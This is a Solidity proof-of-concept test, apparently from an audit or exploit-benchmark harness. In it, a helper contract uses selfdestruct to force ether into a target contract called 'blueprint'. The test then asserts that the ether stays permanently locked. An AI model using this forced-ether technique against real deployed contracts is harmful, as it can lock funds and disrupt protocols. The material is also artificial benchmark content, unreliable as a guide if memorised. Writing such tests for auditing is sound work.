// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ForceETH_444_L00_r4 {
    constructor(address payable target) payable {
        selfdestruct(target);
    }
}

contract Exploit_444_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Force ETH into Blueprint via selfdestruct (no payable entrypoint exists)
        vm.deal(attacker, 1 ether);
        vm.prank(attacker);
        new ForceETH_444_L00_r4{value: 1 ether}(payable(address(blueprint)));

        uint256 locked = address(blueprint).balance;
        assertGt(locked, 0, "forced ETH not received");

        // Probe public functions: none are payable and none forward ETH.
        // userTopUp only moves ERC20; payWithERC20 only moves ERC20;
        // createAgentWithToken only moves ERC20. No path drains ETH.
        vm.prank(attacker);
        try blueprint.userTopUp(address(mockToken), 1e18) {} catch {}

        vm.prank(attacker);
        try blueprint.payWithERC20(address(mockToken), 1e18, attacker, address(0xCAFE)) {} catch {}

        // Balance must remain permanently locked; no withdrawal path exists.
        assertEq(address(blueprint).balance, locked, "ETH was drained");
    }
}
